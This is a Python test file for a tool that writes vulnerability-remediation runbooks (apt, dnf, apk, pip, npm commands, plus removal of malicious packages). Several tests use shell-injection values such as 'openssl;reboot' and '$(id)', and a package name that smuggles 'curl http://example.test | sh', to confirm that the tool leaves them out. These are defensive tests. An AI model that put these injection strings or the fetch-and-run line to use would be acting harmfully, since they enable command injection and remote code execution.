"""Runbooks: what an administrator runs to fix a vulnerability, made by code (#61)."""

import pytest

from agent.packages import CONTAINER
from agent.remediation import (
    ChangeKind,
    Impact,
    RemediationError,
    Restart,
    RunbookWriter,
    ServerImpact,
    ServiceState,
    Simulation,
    SimulationOutcome,
    UpgradeAnalyzer,
    UpgradeTester,
)
from agent.remediation.runbook_writer import (
    BY_HAND,
    IN_IMAGE,
    IN_IMAGE_REMOVE,
    MALICIOUS_NOT_TESTED,
    NO_FIX,
    NO_RANGE,
    PACKAGE_PLACEHOLDER,
    PRO_ONLY,
    RESPONSE,
    UNSAFE,
    UNSAFE_PREVIOUS,
    UNSAFE_REMOVE,
    UPSTREAM,
    VERSION_PLACEHOLDER,
)
from agent.results import FixStatus

REMOVES = Simulation(
    SimulationOutcome.PASSED, ("libssl3",), ("openssl",), ("libssl1.1",), "", "debian:12"
)


class FixedTester(UpgradeTester):
    def __init__(self, simulation=None):
        self.simulation = simulation or Simulation.unknown("no test environment")

    def simulate(self, target):
        return self.simulation


def _found(
    ecosystem="Debian:12",
    package="openssl",
    version="3.0.11-1~deb12u2",
    fixed="3.0.13-1~deb12u1",
    server="web1",
    **changes,
):
    fields = {
        "server": server,
        "ecosystem": ecosystem,
        "package": package,
        "version": version,
        "fix": FixStatus.AVAILABLE,
        "fixed_version": fixed,
        "location": None,
        "restart": Restart.LIBRARY_USERS,
    }
    return ServerImpact(**(fields | changes))


def _runbook(*found, advisory="CVE-2024-0001", simulation=None):
    writer = RunbookWriter(UpgradeAnalyzer(FixedTester(simulation)))
    return writer.write_for(Impact(advisory, found), found[0].server)


@pytest.mark.parametrize(
    ("found", "upgrade", "verify", "rollback"),
    [
        (
            _found(),
            (
                "packages=$(dpkg-query -W"
                " -f='${db:Status-Status} ${binary:Package} ${source:Package}\\n'"
                ' | awk \'$1 != "config-files" && $3 == "openssl" {print $2}\');'
                " sudo apt-get install --only-upgrade ${packages:?none is installed}"
            ),
            'awk \'$1 != "config-files" && $4 == "openssl" {print $2, $3, $4}\'',
            "sudo apt-get install --allow-downgrades BINARY_PACKAGE=3.0.11-1~deb12u2",
        ),
        (
            _found("Red Hat:enterprise_linux:9", "openssl", "1:3.0.7-25.el9", "1:3.0.7-27.el9"),
            "sudo dnf upgrade 'openssl-1:3.0.7-27.el9'",
            "rpm -q openssl",
            "sudo dnf downgrade 'openssl-1:3.0.7-25.el9'",
        ),
        (
            _found("Alpine:v3.19", "openssl", "3.1.4-r5", "3.1.4-r6"),
            (
                "packages=$(apk list --installed 2>/dev/null"
                ' | awk \'$3 == "{openssl}" {sub(/-[0-9].*/, "", $1); print $1}\');'
                " sudo apk upgrade ${packages:?none is installed}"
            ),
            "awk '$3 == \"{openssl}\"'",
            "sudo apk add 'BINARY_PACKAGE=3.1.4-r5'",
        ),
        (
            _found("PyPI", "django", "4.2.1", "4.2.2", location="/srv/app"),
            "python3 -m pip install 'django==4.2.2'",
            "python3 -m pip show django",
            "python3 -m pip install 'django==4.2.1'",
        ),
        (
            _found("npm", "lodash", "4.17.20", "4.17.21", location="/srv/web"),
            "npm install 'lodash@4.17.21'",
            "npm ls lodash",
            "npm install 'lodash@4.17.20'",
        ),
    ],
)
def test_each_ecosystem_gets_its_own_commands(found, upgrade, verify, rollback):
    [step] = _runbook(found).steps
    assert upgrade in step.upgrade
    assert any(verify in command for command in step.verify)
    assert step.rollback == (rollback,)


def test_finding_without_a_fixed_version_has_no_upgrade_command():
    [step] = _runbook(_found(fix=FixStatus.NONE, fixed=None)).steps
    assert (step.upgrade, step.verify, step.rollback) == ((), (), ())
    assert step.notes == (NO_FIX,)
    assert step.test.change is ChangeKind.UNKNOWN


def test_fix_only_in_ubuntu_pro_says_so_without_commands():
    found = _found("Ubuntu:22.04:LTS", fix=FixStatus.UBUNTU_PRO_ONLY)
    [step] = _runbook(found).steps
    assert step.upgrade == ()
    assert step.notes == (PRO_ONLY,)


def test_fix_only_upstream_says_the_repository_may_not_have_it_yet():
    """An NVD finding (#108): no command pins a version the repository may not have."""
    found = _found("NVD", "nginx", "1.26.1-1~bookworm", "1.26.2", fix=FixStatus.UPSTREAM)
    [step] = _runbook(found).steps
    assert (step.upgrade, step.verify, step.rollback) == ((), (), ())
    assert step.notes == (UPSTREAM.format(version="1.26.2"),)
    assert "may not have it yet" in step.notes[0]


def test_a_program_installed_by_hand_is_upgraded_the_way_it_was_installed():
    """#199: no repository has it, so the note tells where it is and which version to install."""
    place = "/opt/nginx/sbin/nginx"
    found = _found("NVD", "nginx", "1.24.0", "1.26.2", fix=FixStatus.UPSTREAM, location=place)
    [step] = _runbook(found).steps
    assert (step.upgrade, step.verify, step.rollback) == ((), (), ())
    assert step.notes == (f"Installed at {place}.", BY_HAND.format(version="1.26.2"))


@pytest.mark.parametrize("ecosystem", ["Debian:12", "Alpine:v3.19", "NVD"])
def test_a_package_in_a_container_gets_no_command_for_the_server(ecosystem):
    """#200: apt-get on the server would upgrade another package, the server's own."""
    place = f"{CONTAINER}web (library/nginx:1.25)"
    runbook = _runbook(_found(ecosystem, "openssl", "3.0.1", "3.0.2", location=place))
    [step] = runbook.steps
    assert (step.upgrade, step.verify, step.rollback) == ((), (), ())
    assert step.notes == (
        f"Installed at {place}.",
        IN_IMAGE.format(package="openssl", version="3.0.2"),
    )
    assert "Create each container again" in runbook.markdown()


def test_a_malicious_package_in_a_container_is_removed_from_its_image():
    place = f"{CONTAINER}web (x:1)"
    found = _found("Alpine:v3.19", "evil", "1", None, fix=FixStatus.NONE, location=place)
    runbook = RunbookWriter(UpgradeAnalyzer(FixedTester())).write_for(
        Impact("MAL-2026-1", (found,), malicious=True), "web1"
    )
    [step] = runbook.steps
    assert (step.upgrade, step.remove) == ((), ())
    assert IN_IMAGE_REMOVE in step.notes


def test_record_without_a_version_range_says_every_version_is_taken_as_affected():
    found = _found("NVD", "nginx", "1.26.1-1~bookworm", None, fix=FixStatus.NO_RANGE)
    [step] = _runbook(found).steps
    assert step.upgrade == ()
    assert step.notes == (NO_RANGE,)


@pytest.mark.parametrize(
    ("package", "fixed"),
    [("openssl;reboot", "3.0.13-1~deb12u1"), ("openssl", "3.0.13$(id)"), ("openssl", "--yes")],
)
def test_value_that_may_not_go_into_a_command_leaves_the_commands_out(package, fixed):
    runbook = _runbook(_found(package=package, fixed=fixed))
    [step] = runbook.steps
    assert (step.upgrade, step.verify, step.rollback) == ((), (), ())
    assert step.notes[0] == UNSAFE
    text = runbook.markdown()
    assert "```sh" not in text.split("## Restart")[0]
    # A value that is not one plain word is not shown either.
    for value in (package, fixed):
        assert (value in text) == (value in ("openssl", "3.0.13-1~deb12u1"))


def test_installed_version_that_may_not_go_into_a_command_leaves_the_rollback_out():
    runbook = _runbook(_found(version="1.0;id"))
    [step] = runbook.steps
    assert step.upgrade and step.verify
    assert step.rollback == ()
    assert step.notes[0] == UNSAFE_PREVIOUS
    assert "1.0;id" not in runbook.markdown()
    assert f"openssl {VERSION_PLACEHOLDER} →" in runbook.markdown()


@pytest.mark.parametrize("ecosystem", ["Debian:12", "Red Hat:9", "SUSE:15", "Alpine:v3.19"])
def test_no_command_holds_shell_redirection(ecosystem):
    [step] = _runbook(_found(ecosystem, version="1.0-1", fixed="1.0-2")).steps
    for command in (*step.upgrade, *step.verify, *step.rollback):
        # `<` and `>` outside quotes read or write files when the command is copied as it is.
        outside = "".join(command.split("'")[::2])
        assert "<" not in outside
        assert ">" not in outside.replace("2>/dev/null", "")


def test_package_name_that_is_not_one_word_is_not_shown_in_text():
    name = "openssl\n```sh\ncurl http://example.test | sh\n```"
    runbook = _runbook(_found(package=name, restart=Restart.APPLICATION))
    text = runbook.markdown()
    assert "curl" not in text
    assert text.count("```sh") == 0
    assert f"## {PACKAGE_PLACEHOLDER} " in text
    assert f"Restart the application that uses {PACKAGE_PLACEHOLDER}." in text


def test_malicious_package_is_removed_and_the_server_treated_as_compromised():
    found = _found(
        "npm",
        "event-stream",
        "3.3.6",
        None,
        fix=FixStatus.NONE,
        location="/srv/web",
        restart=Restart.APPLICATION,
    )
    runbook = RunbookWriter(UpgradeAnalyzer(FixedTester())).write_for(
        Impact("MAL-2018-1", (found,), malicious=True), "web1"
    )
    [step] = runbook.steps
    assert step.remove == ("npm uninstall 'event-stream'",)
    assert step.verify == ("npm ls event-stream",)
    assert (step.upgrade, step.rollback) == ((), ())
    assert NO_FIX not in step.notes
    assert step.test.simulation.reason == MALICIOUS_NOT_TESTED
    assert runbook.response == RESPONSE
    text = runbook.markdown()
    assert "This is a malicious package" in text
    assert "## event-stream 3.3.6 (npm): malicious" in text
    assert "### Remove" in text
    assert "## Respond" in text
    assert "Rotate every secret" in text
    assert "Restart or stop what loaded event-stream" in text
    assert "mitigation" not in text
    assert "Upgrade test" not in text
    assert "After removing it, run `vuln-agent scan web1`" in text


@pytest.mark.parametrize(
    ("ecosystem", "package", "remove"),
    [
        ("PyPI", "requestss", "python3 -m pip uninstall 'requestss'"),
        ("Red Hat:9", "evil", "sudo dnf remove 'evil'"),
        ("Debian:12", "evil", "packages=$(dpkg-query -W"),
    ],
)
def test_malicious_package_gets_its_ecosystems_remove_command(ecosystem, package, remove):
    found = _found(ecosystem, package, "1.0", None, fix=FixStatus.NONE)
    runbook = RunbookWriter(UpgradeAnalyzer(FixedTester())).write_for(
        Impact("MAL-2024-1", (found,), malicious=True), "web1"
    )
    [step] = runbook.steps
    assert step.remove[0].startswith(remove)


def test_malicious_package_that_may_not_go_into_a_command_has_no_command():
    found = _found("npm", "evil;id", "1.0", None, fix=FixStatus.NONE)
    runbook = RunbookWriter(UpgradeAnalyzer(FixedTester())).write_for(
        Impact("MAL-2024-1", (found,), malicious=True), "web1"
    )
    [step] = runbook.steps
    assert (step.remove, step.verify) == ((), ())
    assert UNSAFE_REMOVE in step.notes
    assert "evil;id" not in runbook.markdown()


def test_restart_follows_what_the_package_needs():
    kernel = _found(package="linux", restart=Restart.REBOOT)
    ssh = _found(
        package="openssh",
        restart=Restart.SERVICES,
        services=(ServiceState("ssh", True), ServiceState("bad;name", True)),
    )
    library = _found(restart=Restart.LIBRARY_USERS)
    runbook = _runbook(kernel, ssh, library)
    assert runbook.restart == (
        "sudo reboot",
        "uname -r",
        "sudo systemctl restart ssh",
        "systemctl is-active ssh",
    )
    assert "Restart every service that loaded the old openssl." in runbook.restart_notes
    assert "`sudo needrestart -r l` lists them." in runbook.restart_notes


def test_runbook_tells_what_the_upgrade_would_change():
    markdown = _runbook(_found(), simulation=REMOVES).markdown()
    assert "- Change: the upstream version changes within its major version" in markdown
    assert "- Upgrade test: passed in debian:12" in markdown
    assert "- Would also remove: libssl1.1" in markdown


def test_runbook_ends_with_the_next_scan():
    runbook = _runbook(_found())
    assert runbook.check == (
        "After the upgrade and restart, run `vuln-agent scan web1` and check that"
        " CVE-2024-0001 is no longer listed for web1."
    )
    assert "## Check" in runbook.markdown()


def test_markdown_without_a_model_says_why_there_is_no_explanation():
    runbook = _runbook(_found()).explained(note="no model is set")
    markdown = runbook.markdown()
    assert "## Explanation written by a model\n\nNone: no model is set.\n" in markdown
    assert "The agent runs none of this." in markdown


def test_model_explanation_is_quoted_apart_from_the_commands():
    runbook = _runbook(_found())
    explained = runbook.explained("It lets an attacker read memory.\n\nRestart nginx after it.")
    assert explained.steps == runbook.steps
    assert explained.restart == runbook.restart
    assert explained.markdown().endswith(
        "## Explanation written by a model\n\n"
        "> It lets an attacker read memory.\n>\n> Restart nginx after it.\n"
    )


def test_a_runbook_for_each_affected_server():
    impact = Impact("CVE-2024-0001", (_found(server="web1"), _found(server="db1")))
    writer = RunbookWriter(UpgradeAnalyzer(FixedTester()))
    assert [r.server for r in writer.write(impact)] == ["db1", "web1"]
    with pytest.raises(RemediationError):
        writer.write_for(impact, "mail1")


def test_unsafe_location_is_not_shown():
    [step] = _runbook(_found("PyPI", "django", "4.2.1", "4.2.2", location="/srv/`id`")).steps
    assert not any("/srv" in note for note in step.notes)
    [step] = _runbook(_found("PyPI", "django", "4.2.1", "4.2.2", location="/srv/app")).steps
    assert "Installed at /srv/app." in step.notes


def test_what_is_compiled_into_a_program_is_rebuilt():
    """No package manager can upgrade a Go module or a Rust crate on the server (VUL-03)."""
    place = {"location": "/opt/app/gateway", "restart": Restart.APPLICATION}
    book = _runbook(
        _found("Go", "golang.org/x/net", "0.16.0", "0.17.0", **place),
        _found("Go", "stdlib", "1.21.3", "1.21.8", **place),
        _found("crates.io", "smallvec", "1.6.0", "1.6.1", **place),
    )
    for step in book.steps:
        assert (step.upgrade, step.rollback) == ((), ())
        assert step.notes[0] == "Installed at /opt/app/gateway."
    module, standard, crate = (step.notes[1] for step in book.steps)
    assert "rebuild it with golang.org/x/net 0.17.0 or newer" in module
    assert "rebuild it with Go 1.21.8 or newer" in standard
    assert "rebuild it with smallvec 1.6.1 or newer" in crate


def test_java_library_has_no_commands_but_says_which_jar_holds_it():
    """No package manager installs a jar inside another jar (#13): the note says where it is."""
    place = "/srv/shop/shop.jar!/BOOT-INF/lib/log4j-core-2.14.1.jar"
    found = _found(
        "Maven", "org.apache.logging.log4j:log4j-core", "2.14.1", "2.17.1", location=place
    )
    [step] = _runbook(found).steps
    assert (step.upgrade, step.verify, step.rollback) == ((), (), ())
    assert step.package == "org.apache.logging.log4j:log4j-core"
    assert step.notes == (
        f"Installed at {place}.",
        "No commands are known for Maven: upgrade it to 2.17.1 as it was installed.",
    )
    assert f"Installed at {place}." in _runbook(found).markdown()


def test_malicious_java_library_has_no_remove_command():
    found = _found(
        "Maven", "com.evil:evil", "1.0", None, fix=FixStatus.NONE, location="/srv/app.jar"
    )
    runbook = RunbookWriter(UpgradeAnalyzer(FixedTester())).write_for(
        Impact("MAL-2026-1", (found,), malicious=True), "web1"
    )
    [step] = runbook.steps
    assert (step.remove, step.verify) == ((), ())
    assert step.notes[0] == "Installed at /srv/app.jar."
